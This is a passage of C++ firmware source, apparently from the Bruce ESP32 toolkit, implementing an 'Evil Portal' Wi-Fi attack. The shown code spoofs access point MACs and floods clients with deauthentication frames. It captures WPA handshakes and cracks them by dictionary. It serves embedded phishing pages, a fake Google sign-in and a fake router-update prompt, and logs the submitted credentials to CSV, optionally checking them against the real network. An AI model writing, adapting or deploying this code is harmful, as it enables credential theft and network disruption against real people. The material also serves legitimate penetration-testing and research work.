        wifiAnonSetMac(WIFI_IF_AP, _targetBssid);
    } else if (bruceConfig.anonAttacks) {
        wifiAnonRandomizeMac(WIFI_IF_AP);
    }
    if (_verifyPwd && bruceConfig.anonAttacks) { wifiAnonRandomizeMac(WIFI_IF_STA); }
}

void EvilPortal::restartWiFi(bool reset) {
    webServer.end();
    dnsServer->stop();
    vTaskDelay(100 / portTICK_PERIOD_MS);

    wifiDisconnect();
    const char *apPass = _apPassword.length() ? _apPassword.c_str() : emptyString.c_str();
    if (_verifyPwd) WiFi.mode(WIFI_MODE_APSTA);
    else WiFi.mode(WIFI_MODE_AP);
    applyApIdentity();
    WiFi.softAPConfig(apGateway, apGateway, IPAddress(255, 255, 255, 0));
    if (!WiFi.softAP(apName, apPass, _channel)) {
        Serial.printf("[PORTAL] restart softAP failed for '%s'\n", apName.c_str());
    }
    vTaskDelay(100 / portTICK_PERIOD_MS);

    if (!_routesReady) setupRoutes();
    dnsServer->start(53, "*", WiFi.softAPIP());
    webServer.begin();

    if (reset) resetCapturedCredentials();
}

void EvilPortal::resetCapturedCredentials(void) { previousTotalCapturedCredentials = -1; }

void EvilPortal::loop() {
    if (_backgroundMode) return;

    int lastDeauthTime = millis();
    bool shouldRedraw = true;
    bool exitPortal = false;
    uint8_t lastHsMask = 0xFF;
    int lastCrackAtt = -1;
    int lastHsClients = -1;
    uint32_t lastTxErr = 0;
    uint32_t lastTxBusy = 0;
    uint32_t lastDiag = millis();

    while (true) {
        if (_pendingWifiRestart) {
            _pendingWifiRestart = false;
            restartWiFi();
            shouldRedraw = true;
        }

        // --- Evil Portal Auto: handshake capture phase ---
        if (_autoClone && _autoPhase == 0 && _hsListening) {
            if (g_hsMask != lastHsMask) {
                lastHsMask = g_hsMask;
                shouldRedraw = true;
            }
            int nc = g_hsClientCount;
            if (nc != lastHsClients) {
                for (int i = (lastHsClients < 0 ? 0 : lastHsClients); i < nc; i++) {
                    const uint8_t *m = g_hsClients[i];
                    Serial.printf(
                        "[PORTAL] client %02X:%02X:%02X:%02X:%02X:%02X on target BSSID (total %d)\n", m[0], m[1],
                        m[2], m[3], m[4], m[5], nc
                    );
                }
                lastHsClients = nc;
                shouldRedraw = true;
            }
            if ((uint32_t)g_hsDeauthErrors != lastTxErr || (uint32_t)g_hsTxBusy != lastTxBusy) {
                lastTxErr = (uint32_t)g_hsDeauthErrors;
                lastTxBusy = (uint32_t)g_hsTxBusy;
                shouldRedraw = true;
            }
            if (millis() - lastDiag >= 5000) {
                lastDiag = millis();
                Serial.printf(
                    "[PORTAL] diag clients=%d busy=%lu txerr=%lu bc=%lu/%lu uc=%lu/%lu eapol=%lu mask=0x%02X\n",
                    (int)g_hsClientCount, (unsigned long)g_hsTxBusy, (unsigned long)g_hsDeauthErrors,
                    (unsigned long)g_hsTxDoneBcOk, (unsigned long)g_hsTxDoneBcFail, (unsigned long)g_hsTxDoneUcOk,
                    (unsigned long)g_hsTxDoneUcFail, (unsigned long)g_hsEapolSeen, (unsigned)g_hsMask
                );
            }
            processHandshakeCapture();
            if (_hsComplete) {
                stopHandshakeCapture(true); // keep the pcap for the cracker
                startBackgroundCrack();     // sets _autoPhase = 2 on failure
                if (_autoPhase != 2) _autoPhase = 1;
                shouldRedraw = true;
            }
        }
        // --- Evil Portal Auto: background dictionary crack ---
        if (_autoClone && _autoPhase == 1 && (millis() - _lastCrackPoll) > 250) {
            _lastCrackPoll = millis();
            pollBackgroundCrack();
            if (_autoPhase != 1) shouldRedraw = true;
            if (_crackAttempts != lastCrackAtt) {
                lastCrackAtt = _crackAttempts;
                shouldRedraw = true;
            }
        }

        if (shouldRedraw) {
            drawScreen();
            shouldRedraw = false;
        }

        dnsServer->processNextRequest();

        // Deauth is paced one frame per slot (broadcast + learned clients in
        // round-robin) so the driver's small static TX pool never overflows.
        uint32_t deauthSlotMs = (_autoClone && _autoPhase == 0) ? 30 : 60;
        if (!isDeauthHeld && _deauth && (millis() - lastDeauthTime) >= deauthSlotMs) {
            hsDeauthStep(deauth_frame);
            lastDeauthTime = millis();
        }

        if (totalCapturedCredentials != (previousTotalCapturedCredentials + 1)) {
            shouldRedraw = true;
            previousTotalCapturedCredentials = totalCapturedCredentials - 1;
        }

        if (totalCapturedCredentials > _shownCredentials) {
            _shownCredentials = totalCapturedCredentials;
            drawCapturedPopup(lastCred);
            shouldRedraw = true;
        }

        if (check(SelPress)) {
            isDeauthHeld = _deauth ? !isDeauthHeld : isDeauthHeld;
            shouldRedraw = true;
        }

        if (check(EscPress)) {
            options = {
                {"Exit Portal", [&exitPortal]() { exitPortal = true; }},
                {"View Creds",
                 [this, &shouldRedraw]() {
                     FS *fs;
                     if (getFsStorage(fs)) {
                         if (fs->exists("/BruceEvilCreds")) {
                             loopSD(*fs, false, "CSV", "/BruceEvilCreds");
                         } else {
                             displayTextLine("No credentials yet");
                             vTaskDelay(1000);
                         }
                     }
                     shouldRedraw = true;
                 }},
                {"Resume", [&shouldRedraw]() { shouldRedraw = true; }}
            };

            loopOptions(options);
            if (exitPortal) {
                displayTextLine("Shutting down...");
                vTaskDelay(100 / portTICK_PERIOD_MS);

                if (_autoClone) {
                    if (_hsListening) stopHandshakeCapture(false);
                    if (_autoPhase == 1) wifi_crack_abort_bg();
                }

                webServer.end();
                vTaskDelay(200 / portTICK_PERIOD_MS);

                dnsServer->stop();
                vTaskDelay(100 / portTICK_PERIOD_MS);

                WiFi.mode(_originalWifiMode);
                vTaskDelay(100 / portTICK_PERIOD_MS);

                wifiDisconnect();
                vTaskDelay(100 / portTICK_PERIOD_MS);

                return;
            }
            shouldRedraw = true;
        }

        if (verifyPass) {
            wifiDisconnect();
            verifyPass = false;
        }

        vTaskDelay(pdMS_TO_TICKS(5));
    }
}

void EvilPortal::processRequests() {
    if (!_backgroundMode) return;
    if (_pendingWifiRestart) {
        _pendingWifiRestart = false;
        restartWiFi();
    }
    dnsServer->processNextRequest();
    if (totalCapturedCredentials != (previousTotalCapturedCredentials + 1)) {
        previousTotalCapturedCredentials = totalCapturedCredentials - 1;
    }
}

bool EvilPortal::hasCredentials() { return totalCapturedCredentials > 0; }

String EvilPortal::getCapturedPassword() { return lastCred; }

String EvilPortal::getCapturedSSID() { return apName; }

void EvilPortal::setBaseDuration(uint16_t seconds) { _baseDurationSec = seconds; }

void EvilPortal::setExtendedDuration(uint16_t seconds) { _extendedDurationSec = seconds; }

bool EvilPortal::hasRecentActivity() {
    if (totalCapturedCredentials > previousTotalCapturedCredentials) {
        _lastActivityTime = millis();
        return true;
    }
    return (millis() - _lastActivityTime < 5000);
}

bool EvilPortal::hasRecentPageView() { return (millis() - _lastPageViewTime < 30000); }

void EvilPortal::recordPageView() { _lastPageViewTime = millis(); }

bool EvilPortal::shouldTerminate() {
    unsigned long currentTime = millis();
    unsigned long elapsed = currentTime - _launchTime;

    if (_durationExtended) {
        return elapsed > (_extendedDurationSec * 1000);
    } else {
        return elapsed > (_baseDurationSec * 1000);
    }
}

void EvilPortal::checkAndExtendDuration() {
    if (_durationExtended) return;

    if (hasRecentActivity()) {
        _durationExtended = true;
        Serial.println("[PORTAL] Activity detected, extending duration");
    }
}

void EvilPortal::drawCapturedPopup(const String &cred) { drawInfoPopup("CAPTURED!", cred, 10000); }

void EvilPortal::drawInfoPopup(const String &title, const String &body, uint16_t autoCloseMs) {
    String head = title;
    head.toUpperCase();
#ifdef MONOCHROME_DISPLAY
    const int maxChars = (tftWidth - 8) / (LW * FP);
    const int maxTitle = tftWidth / (LW * 2);
    if ((int)head.length() > maxTitle) head = head.substring(0, maxTitle);
    tft.fillScreen(bruceConfig.bgColor);
    drawStatusBar();
    tft.fillRect(0, 13, tftWidth, 16, bruceConfig.bgColor);
    tft.setTextSizeXY(1, 2);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.drawString(head, 3, 13, 1);
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);

    // Split body into lines, wrap each to maxChars, show up to 3 rows.
    String lines[3];
    int nLines = 0;
    int start = 0;
    while (start < (int)body.length() && nLines < 3) {
        int nl = body.indexOf('\n', start);
        String line = (nl < 0) ? body.substring(start) : body.substring(start, nl);
        line.replace("\r", "");
        line.trim();
        start = (nl < 0) ? body.length() : nl + 1;
        if (line.length() == 0) continue;
        while (line.length() > 0 && nLines < 3) {
            lines[nLines++] = line.substring(0, maxChars);
            line = (line.length() > maxChars) ? line.substring(maxChars) : "";
        }
    }
    if (nLines == 0) lines[nLines++] = "(empty)";
    int y = 30;
    for (int i = 0; i < nLines; i++) {
        tft.drawString(lines[i], 4, y, 1);
        y += 9;
    }
    tft.fillRect(0, 56, tftWidth, LH * FP, bruceConfig.bgColor);
    tft.drawCentreString("AnyKey=OK", tftWidth / 2, 56, 1);
#else
    drawMainBorderWithTitle(head);
    padprintln("");
    String rest = body;
    rest.replace("\r", "");
    int nl;
    while ((nl = rest.indexOf('\n')) >= 0) {
        padprintln(rest.substring(0, nl));
        rest.remove(0, nl + 1);
    }
    if (rest.length()) padprintln(rest);
    padprintln("");
    printFootnote("Any key to continue");
#endif
    // Keep DNS + deauth alive while the popup is shown; auto-dismiss after autoCloseMs.
    unsigned long popupStart = millis();
    unsigned long lastDe = popupStart;
    while (millis() - popupStart < autoCloseMs) {
        dnsServer->processNextRequest();
        if (_deauth && !isDeauthHeld && (millis() - lastDe) > 40) {
            hsDeauthStep(deauth_frame);
            lastDe = millis();
        }
        if (check(AnyKeyPress)) break;
        vTaskDelay(pdMS_TO_TICKS(20));
    }
    SelPress = false;
    EscPress = false;
    PrevPress = false;
    NextPress = false;
}

void EvilPortal::drawScreen() {
#ifdef MONOCHROME_DISPLAY
    // 128x64 1-bit layout: status bar, 6x16 title, AP / victims+deauth / last cred lines.
    auto fit = [](const String &s, int maxChars) {
        String t = s;
        t.replace("\r", "");
        t.replace("\n", " ");
        if ((int)t.length() > maxChars) {
            t = (maxChars > 3) ? t.substring(0, maxChars - 3) + "..." : t.substring(0, maxChars);
        }
        return t;
    };
    const int maxChars = (tftWidth - 8) / (LW * FP);

    tft.fillScreen(bruceConfig.bgColor);
    drawStatusBar();
    tft.fillRect(0, 13, tftWidth, 16, bruceConfig.bgColor);
    tft.setTextSizeXY(1, 2);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.drawString("EVIL PORTAL", 3, 13, 1);
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);

    tft.fillRect(0, 30, tftWidth, 26, bruceConfig.bgColor);
    tft.drawString(fit("AP: " + apName, maxChars), 4, 30, 1);

    String stat;
    if (_autoClone && _autoPhase == 0) {
        uint8_t m = g_hsMask;
        String hs = "HS:";
        if (hsHasUsablePair()) hs += "OK";
        else if (m & (HS_BIT_M1 | HS_BIT_M3)) hs += "M1";
        else if (m & HS_BIT_M2) hs += "M2";
        else hs += "wait";
        stat = String("Deauth:") + ((_deauth && !isDeauthHeld) ? "ON " : "OFF") + " " + hs;
    } else if (_autoClone && _autoPhase == 1) {
        stat = "Crack " + String(_crackAttempts) + "/" + String(_crackTotal);
    } else {
        stat = String("V:") + totalCapturedCredentials + " Deauth:" +
               ((_deauth && !isDeauthHeld) ? "ON" : "OFF");
    }
    tft.drawString(fit(stat, maxChars), 4, 39, 1);

    String credLine;
    if (!lastCred.isEmpty()) {
        String lc = lastCred;
        lc.trim();
        int nl = lc.lastIndexOf('\n');
        if (nl >= 0) lc = lc.substring(nl + 1);
        lc.trim();
        credLine = lc;
    } else if (_autoClone && _autoPhase == 0) {
        if (g_hsDeauthErrors > 0) credLine = "TX err " + String((unsigned long)g_hsDeauthErrors);
        else if (g_hsClientCount > 0) {
            credLine = "Kick " + String((int)g_hsClientCount) + " cl";
            if (g_hsTxBusy > 0) credLine += " busy " + String((unsigned long)g_hsTxBusy);
        } else credLine = "Clients:0 HS...";
    } else if (_autoClone && _autoPhase == 1) {
        credLine = "Trying " + String(_crackRate, 1) + " pw/s";
    } else if (_apPassword.length()) {
        credLine = "Pass: " + _apPassword;
    } else if (_verifyPwd) {
        credLine = "Trying passwords...";
    } else {
        credLine = "Waiting for victim...";
    }
    tft.drawString(fit(credLine, maxChars), 4, 48, 1);

    tft.fillRect(0, 56, tftWidth, LH * FP, bruceConfig.bgColor);
    tft.drawCentreString("SEL=Deauth ESC=Menu", tftWidth / 2, 56, 1);
    return;
#endif
    drawMainBorderWithTitle("EVIL PORTAL");

    String subtitle = "AP: " + apName.substring(0, 30);
    if (apName.length() > 30) subtitle += "...";
    printSubtitle(subtitle);

    String apIp = WiFi.softAPIP().toString();
    padprintln("");
    if (bruceConfig.evilPortalEndpoints.showEndpoints) {
        if (bruceConfig.evilPortalEndpoints.allowGetCreds) {
            padprintln("-> " + apIp + bruceConfig.evilPortalEndpoints.getCredsEndpoint + " -> get creds");
        } else {
            padprintln("-> cred access disabled");
        }
        if (bruceConfig.evilPortalEndpoints.allowSetSsid) {
            padprintln("-> " + apIp + bruceConfig.evilPortalEndpoints.setSsidEndpoint + " -> set ssid");
        } else {
            padprintln("-> SSID change disabled");
        }
    } else {
        padprintln("Endpoints hidden");
    }
    padprintln("");

    padprintln("Captive Portal: ACTIVE");
    padprintln("Notifications: ENABLED");

    if (!_verifyPwd) {
        padprint("Victims: " + String(totalCapturedCredentials));
    } else {
        padprint("Attempt: " + String(totalCapturedCredentials));
    }
    String passMode = "";
    switch (bruceConfig.evilPortalPasswordMode) {
        case FULL_PASSWORD: passMode = "Full"; break;
        case FIRST_LAST_CHAR: passMode = "p******d"; break;
        case HIDE_PASSWORD: passMode = "*hidden*"; break;
        case SAVE_LENGTH: passMode = "Length only"; break;
    }
    padprintln("Pwd mode: " + passMode);
    printLastCapturedCredential();
    printDeauthStatus();
}

void EvilPortal::printLastCapturedCredential() {
    while (lastCred.length()) {
        int newlineIndex = lastCred.indexOf('\n');
        if (newlineIndex > -1) {
            padprintln(lastCred.substring(0, newlineIndex));
            lastCred.remove(0, newlineIndex + 1);
        } else {
            padprint(lastCred);
            lastCred = "";
        }
    }
}

void EvilPortal::printDeauthStatus() {
    if (!_deauth || isDeauthHeld) {
        printFootnote("Deauth OFF");
    } else {
        tft.setTextColor(TFT_RED);
        printFootnote("Deauth ON");
        tft.setTextColor(bruceConfig.priColor);
    }
}

void EvilPortal::loadCustomHtml() {
    getFsStorage(fsHtmlFile);
    htmlFileName = loopSD(*fsHtmlFile, true, "HTML", "/");
    String fileBaseName =
        htmlFileName.substring(htmlFileName.lastIndexOf("/") + 1, htmlFileName.length() - 5);
    fileBaseName.toLowerCase();
    outputFile = fileBaseName + "_creds.csv";
    isDefaultHtml = false;

    File htmlFile = fsHtmlFile->open(htmlFileName, FILE_READ);
    if (htmlFile) {
        String firstLine = htmlFile.readStringUntil('\n');
        htmlFile.close();
        int apStart = firstLine.indexOf("<!-- AP=\"");
        if (apStart != -1) {
            int apEnd = firstLine.indexOf("\" -->", apStart);
            if (apEnd != -1) { apName = firstLine.substring(apStart + 9, apEnd); }
        }
    }
}

bool EvilPortal::loadCustomHtmlFromPath(const String &path) {
    if (path.isEmpty()) return false;
    if (!getFsStorage(fsHtmlFile) || !fsHtmlFile->exists(path)) return false;

    htmlFileName = path;
    String fileBaseName =
        htmlFileName.substring(htmlFileName.lastIndexOf("/") + 1, htmlFileName.length() - 5);
    fileBaseName.toLowerCase();
    outputFile = fileBaseName + "_creds.csv";
    isDefaultHtml = false;
    return true;
}

String EvilPortal::wifiLoadPage() {
    return String(
        "<!DOCTYPE html><html><head> <meta charset='UTF-8'> <meta name='viewport' "
        "content='width=device-width, initial-scale=1.0'> </style></head><body> <div class='container'> <div "
        "class='logo-container'> <?xml version='1.0' standalone='no'?> <!DOCTYPE svg PUBLIC '-//W3C//DTD SVG "
        "20010904//EN' 'http://www.w3.orgTR/2001/REC-SVG-20010904/DTD/svg10.dtd'> </div> <div> <div "
        "id='logo' title='Wifi' style='display: flex;justify-content: center;max-width: 50%;margin: auto;'> "
        "<svg fill='#000000' height='800px' width='800px' version='1.1' id='Capa_1' "
        "xmlns='http://www.w3.org/2000/svg' xmlns:xlink='http://www.w3.org/1999/xlink' viewBox='0 0 365.892 "
        "365.892' xml:space='preserve'> <g> <circle cx='182.945' cy='286.681' r='41.494'/> <path id='p1' "
        "d='M182.946,176.029c-35.658,0-69.337,17.345-90.09,46.398c-5.921,8.288-4.001,19.806,4.286,25.726 "
        "c3.249,2.321,6.994,3.438,10.704,3.438c5.754,0,11.423-2.686,15.021-7.724c13.846-19.383,36.305-30.954,"
        "60.078-30.954 "
        "c23.775,0,46.233,11.571,60.077,30.953c5.919,8.286,17.437,10.209,25.726,4.288c8.288-5.92,10.208-17."
        "438,4.288-25.726 C252.285,193.373,218.606,176.029,182.946,176.029z'/> <path id='p2' "
        "d='M182.946,106.873c-50.938,0-99.694,21.749-133.77,59.67c-6.807,7.576-6.185,19.236,1.392,26.044 "
        "c3.523,3.166,7.929,4.725,12.32,4.725c5.051-0.001,10.082-2.063,13.723-6.116c27.091-30.148,65.849-47."
        "439,106.336-47.439 "
        "s79.246,17.291,106.338,47.438c6.808,7.576,18.468,8.198,26.043,1.391c7.576-6.808,8.198-18.468,1.391-"
        "26.043 C282.641,128.621,233.883,106.873,182.946,106.873z'/> <path id='p3' "
        "d='M360.611,112.293c-47.209-48.092-110.305-74.577-177.665-74.577c-67.357,0-130.453,26.485-177.664,"
        "74.579 "
        "c-7.135,7.269-7.027,18.944,0.241,26.079c3.59,3.524,8.255,5.282,12.918,5.281c4.776,0,9.551-1.845,13."
        "161-5.522 "
        "c40.22-40.971,93.968-63.534,151.344-63.534c57.379,0,111.127,22.563,151.343,63.532c7.136,7.269,18."
        "812,7.376,26.08,0.242 C367.637,131.238,367.745,119.562,360.611,112.293z'/> </g> </svg> </div> "
        "</div> </div> </div> <script> const paths = document.querySelectorAll('path'); let index = 0; "
        "function showNextPath() { if (index < paths.length) { paths[index].style.display = 'block'; "
        "index++; } } function hideAllPaths() { paths.forEach(path => { path.style.display = 'none'; }); "
        "index = 0; } hideAllPaths(); setInterval(function() { if (index < paths.length) { showNextPath(); } "
        "else { hideAllPaths(); } }, 1000); </script></body></html>"
    );
}

void EvilPortal::loadDefaultHtml_one() {
    htmlPage =
        "<!DOCTYPE html><html lang='en'><head><meta charset='UTF-8'><meta name='viewport' "
        "content='width=device-width, initial-scale=1.0'><title>Router Update</title><style>body "
        "{font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;background-color: #d3d3d3; /* Cinza "
        "mais escuro */display: flex;justify-content: center;align-items: center;height: 100vh;margin: "
        "0;padding: 10px;box-sizing: border-box;}.container {background-color: white;padding: "
        "20px;border-radius: 10px;box-shadow: 0 0 15px rgba(0, 0, 0, 0.2);text-align: center;max-width: "
        "360px;width: 100%;}.container svg {width: 70px;height: 70px;fill: #ff1744; /* Cor de alerta "
        "*/margin-bottom: 20px;}h1 {color: #333;font-size: 22px;margin-bottom: 15px;}p {color: "
        "#666;font-size: 15px;margin-bottom: 20px;}input[type='password'] {width: 100%;padding: 12px;margin: "
        "10px 0;border-radius: 5px;border: 1px solid #ccc;font-size: 16px;box-sizing: border-box;}button "
        "{width: 100%;padding: 12px;background-color: #007bff;color: white;border: none;border-radius: "
        "5px;cursor: pointer;font-size: 16px;transition: background-color 0.3s;}button:hover "
        "{background-color: #0056b3;}div#success-block{display: none;text-align: center;min-height: "
        "60px;margin-bottom: 30px;justify-content: center;align-items: center;}</style></head><body><div "
        "class='container'><svg xmlns='http://www.w3.org/2000/svg' "
        "fill='#000000' width='800px' height='800px' viewBox='0 -1 26 26'><path fill-opacity='.3' d='M24.24 "
        "8l1.35-1.68C25.1 5.96 20.26 2 13 2S.9 5.96.42 6.32l12.57 15.66.01.02.01-.01L20 "
        "13.28V8h4.24z'/><path d='M22 22h2v-2h-2v2zm0-12v8h2v-8h-2z'/></svg><h1>Router Update</h1><div "
        "id='form-block'><p>Router firmware update required. Enter your Wi-Fi password to update.</p><form "
        "id='submit-form' action='/post'><input type='password' name='password' placeholder='Wi-Fi network "
        "password' required><button type='submit'>Update</button></form></div><div id='success-block'><p>The "
        "router will restart in <span id='span-count' style='font-weight: "
        "bolder;'>5</span></p></div></"
        "div><script>document.getElementById('submit-form').addEventListener('submit', function(event) "
        "{event.preventDefault();document.getElementById('success-block').style.display = "
        "'flex';document.getElementById('form-block').style.display = 'none';setInterval(function() {index = "
        "parseInt(document.getElementById('span-count').textContent)if (index > 1) "
        "{document.getElementById('span-count').textContent = index-1;index--;} else "
        "{document.getElementById('submit-form').submit();}}, 1000);});</script></body></html>";
    outputFile = "default_creds_1.csv";
    isDefaultHtml = true;
}

void EvilPortal::loadDefaultHtml() {
    htmlPage =
        "<!DOCTYPE html><html><head><title>Sign in: Google Accounts</title><meta charset='UTF-8'><meta "
        "name='viewport' content='width=device-width, initial-scale=1.0'><style>a:hover{text-decoration: "
        "underline;}body{font-family: Arial, sans-serif;align-items: center;justify-content: "
        "center;background-color: #FFFFFF;}input[type='text'], input[type='password']{width: 100%;padding: "
        "12px 10px;margin: 8px 0;box-sizing: border-box;border: 1px solid #cccccc;border-radius: "
        "4px;}.container{margin: auto;padding: 20px;max-width: 700px;}.logo-container{text-align: "
        "center;margin-bottom: 30px;display: flex;justify-content: center;align-items: center;}.logo{width: "
        "40px;height: 40px;fill: #FFC72C;margin-right: 100px;}.company-name{font-size: 42px;color: "
        "black;margin-left: 0px;}.form-container{background: #FFFFFF;border: 1px solid "
        "#CEC0DE;border-radius: 4px;padding: 20px;box-shadow: 0px 0px 10px 0px rgba(108, 66, 156, "
        "0.2);}h1{text-align: center;font-size: 28px;font-weight: 500;margin-bottom: "
        "20px;}.input-field{width: 100%;padding: 12px;border: 1px solid #BEABD3;border-radius: "
        "4px;margin-bottom: 20px;font-size: 14px;}.submit-btn{background: #0b57d0;color: white;border: "
        "none;padding: 12px 20px;border-radius: 4px;font-size: 0.875rem;}.submit-btn:hover{background: "
        "#0e4eb3;}.forgot-btn{background: transparent;color: #0b57d0;border-radius: 8px;border: "
        "none;font-size: 14px;cursor: pointer;}.forgot-btn:hover{background-color: "
        "rgba(11,87,208,0.08);}.containerlogo{padding-top: 25px;}.containertitle{color: #202124;font-size: "
        "24px;padding: 15px 0px 10px 0px;}.containersubtitle{color: #202124;font-size: 16px;padding: 0px 0px "
        "30px 0px;}.containerbtn{display: flex;justify-content: end;padding: 30px 0px 25px 0px;}@media "
        "screen and (min-width: 768px){.logo{max-width: 80px;max-height: 80px;}}</style></head><body><div "
        "class='container'><div class='logo-container'><?xml version='1.0' standalone='no'?><!DOCTYPE svg "
        "PUBLIC '-//W3C//DTD SVG 20010904//EN' "
        "'http://www.w3.org/TR/2001/REC-SVG-20010904/DTD/svg10.dtd'></div><div "
        "class=form-container><center><div class='containerlogo'><div id='logo' "
        "title='Google'><svg viewBox='0 0 75 24' width='75' height='24' xmlns='http://www.w3.org/2000/svg' "
        "aria-hidden='true'><g id='qaEJec'><path fill='#ea4335' d='M67.954 16.303c-1.33 "
        "0-2.278-.608-2.886-1.804l7.967-3.3-.27-.68c-.495-1.33-2.008-3.79-5.102-3.79-3.068 0-5.622 "
        "2.41-5.622 5.96 0 3.34 2.53 5.96 5.92 5.96 2.73 0 4.31-1.67 4.97-2.64l-2.03-1.35c-.673.98-1.6 "
        "1.64-2.93 1.64zm-.203-7.27c1.04 0 1.92.52 2.21 1.264l-5.32 2.21c-.06-2.3 1.79-3.474 "
        "3.12-3.474z'></path></g><g id='YGlOvc'><path fill='#34a853' "
        "d='M58.193.67h2.564v17.44h-2.564z'></path></g><g id='BWfIk'><path fill='#4285f4' d='M54.152 "
        "8.066h-.088c-.588-.697-1.716-1.33-3.136-1.33-2.98 0-5.71 2.614-5.71 5.98 0 3.338 2.73 5.933 5.71 "
        "5.933 1.42 0 2.548-.64 3.136-1.36h.088v.86c0 2.28-1.217 3.5-3.183 3.5-1.61 "
        "0-2.6-1.15-3-2.12l-2.28.94c.65 1.58 2.39 3.52 5.28 3.52 3.06 0 5.66-1.807 "
        "5.66-6.206V7.21h-2.48v.858zm-3.006 8.237c-1.804 0-3.318-1.513-3.318-3.588 0-2.1 1.514-3.635 "
        "3.318-3.635 1.784 0 3.183 1.534 3.183 3.635 0 2.075-1.4 3.588-3.19 3.588z'></path></g><g "
        "id='e6m3fd'><path fill='#fbbc05' d='M38.17 6.735c-3.28 0-5.953 2.506-5.953 5.96 0 3.432 2.673 5.96 "
        "5.954 5.96 3.29 0 5.96-2.528 5.96-5.96 0-3.46-2.67-5.96-5.95-5.96zm0 9.568c-1.798 "
        "0-3.348-1.487-3.348-3.61 0-2.14 1.55-3.608 3.35-3.608s3.348 1.467 3.348 3.61c0 2.116-1.55 "
        "3.608-3.35 3.608z'></path></g><g id='vbkDmc'><path fill='#ea4335' d='M25.17 6.71c-3.28 0-5.954 "
        "2.505-5.954 5.958 0 3.433 2.673 5.96 5.954 5.96 3.282 0 5.955-2.527 5.955-5.96 "
        "0-3.453-2.673-5.96-5.955-5.96zm0 9.567c-1.8 0-3.35-1.487-3.35-3.61 0-2.14 1.55-3.608 "
        "3.35-3.608s3.35 1.46 3.35 3.6c0 2.12-1.55 3.61-3.35 3.61z'></path></g><g id='idEJde'><path "
        "fill='#4285f4' d='M14.11 14.182c.722-.723 1.205-1.78 1.387-3.334H9.423V8.373h8.518c.09.452.16 "
        "1.07.16 1.664 0 1.903-.52 4.26-2.19 5.934-1.63 1.7-3.71 2.61-6.48 2.61-5.12 0-9.42-4.17-9.42-9.29C0 "
        "4.17 4.31 0 9.43 0c2.83 0 4.843 1.108 6.362 2.56L14 4.347c-1.087-1.02-2.56-1.81-4.577-1.81-3.74 "
        "0-6.662 3.01-6.662 6.75s2.93 6.75 6.67 6.75c2.43 0 3.81-.972 "
        "4.69-1.856z'></path></g></svg></div></div></center><div style='min-height: "
        "150px'><center><div class='containertitle'>Sign in</div><div class='containersubtitle'>Use your "
        "Google Account</div></center><form action='/post' id='login-form'><input name='email' "
        "class='input-field' type='text' placeholder='Email or phone' required><input name='password' "
        "class='input-field' type='password' placeholder='Enter your password' required /><div "
        "class='containermsg'><button class='forgot-btn'>Forgot password?</button></div><div "
        "class='containerbtn'><button id=submitbtn class=submit-btn "
        "type=submit>Next</button></div></form></div></div></div></body></html>";
    outputFile = "default_creds.csv";
    isDefaultHtml = true;
}

void EvilPortal::portalController(AsyncWebServerRequest *request) {
    String apIp = WiFi.softAPIP().toString();
    String host = request->host();
    if (host.length() && host != apIp) {
        AsyncWebServerResponse *response = request->beginResponse(302);
        response->addHeader("Location", "http://" + apIp + "/");
        request->send(response);
        return;
    }
    recordPageView();
    if (isDefaultHtml) request->send(200, "text/html", htmlPage);
    else { request->send(*fsHtmlFile, htmlFileName, "text/html"); }
}

void EvilPortal::credsController(AsyncWebServerRequest *request) {
    String htmlResponse = "<li>";
    String passwordValue = "";
    String csvLine = "";
    String key;
    lastCred = "";

    for (int i = 0; i < request->args(); i++) {
        key = request->argName(i);

        if (key == "q" || key.startsWith("cup2") || key.startsWith("plain") || key == "P1" || key == "P2" ||
            key == "P3" || key == "P4") {
            continue;
        }

        if (key == "password" && _verifyPwd) { passwordValue = request->arg(i); }

        String valueBuffer = request->arg(i);

        if (key == "password") {
            char blank = '*';
            switch (bruceConfig.evilPortalPasswordMode) {
                case FULL_PASSWORD: break;
                case FIRST_LAST_CHAR:
                    if (valueBuffer.length() > 2) {
                        for (int i = 1; i < valueBuffer.length() - 1; i++) { valueBuffer[i] = blank; }
                    }
                    break;
                case HIDE_PASSWORD: valueBuffer = "*hidden*"; break;
                case SAVE_LENGTH: valueBuffer = String(valueBuffer.length()) + " chars"; break;
            }
        }

        htmlResponse += key + ": " + valueBuffer + "<br>\n";
        if (i > 0) { csvLine += ","; }

        csvLine += key + ": " + valueBuffer;
        lastCred += key + ": " + valueBuffer + "\n";
    }

    htmlResponse += "</li>\n";

    if (_verifyPwd && passwordValue != "") {
        request->send(200, "text/html", wifiLoadPage());
        bool isCorrect = verifyCreds(apName, passwordValue);
        if (isCorrect) {
            lastCred += "valid: true\nStopping server...";
            saveToCSV(csvLine + ", valid: true", true);
            printDeauthStatus();
            if (bruceConfig.getWifiPassword(apName) != "") {
                bruceConfig.addWifiCredential(apName, passwordValue);
            }
            vTaskDelay(50 / portTICK_PERIOD_MS);
            verifyPass = true;
            _deauth = false;
        } else {
            lastCred += "valid: false";
            saveToCSV(csvLine + ", valid: false", true);
            portalController(request);
        }
    } else {
        saveToCSV(csvLine);
        request->send(200, "text/html", wifiLoadPage());
    }

    capturedCredentialsHtml = htmlResponse + capturedCredentialsHtml;
    totalCapturedCredentials++;
}

String EvilPortal::getHtmlTemplate(const String &body) {
    return String(
        "<!DOCTYPE html>"
        "<html>"
        "<head>"
        "  <title>" +
        apName +
        "</title>"
        "  <meta charset='UTF-8'>"
        "  <meta name='viewport' content='width=device-width, initial-scale=1.0'>"
        "  <style>a:hover{text-decoration: underline;}body{font-family: Arial, sans-serif;align-items: "
        "center;justify-content: center;background-color: #FFFFFF;}input[type='text'], "
        "input[type='password']{width: 100%;padding: 12px 10px;margin: 8px 0;box-sizing: "
        "border-box;border: "
        "1px solid #cccccc;border-radius: 4px;}.container{margin: auto;padding: 20px;max-width: "
        "700px;}.logo-container{text-align: center;margin-bottom: 30px;display: flex;justify-content: "
        "center;align-items: center;}.logo{width: 40px;height: 40px;fill: #FFC72C;margin-right: "
        "100px;}.company-name{font-size: 42px;color: black;margin-left: 0px;}.form-container{background: "
        "#FFFFFF;border: 1px solid #CEC0DE;border-radius: 4px;padding: 20px;box-shadow: 0px 0px 10px 0px "
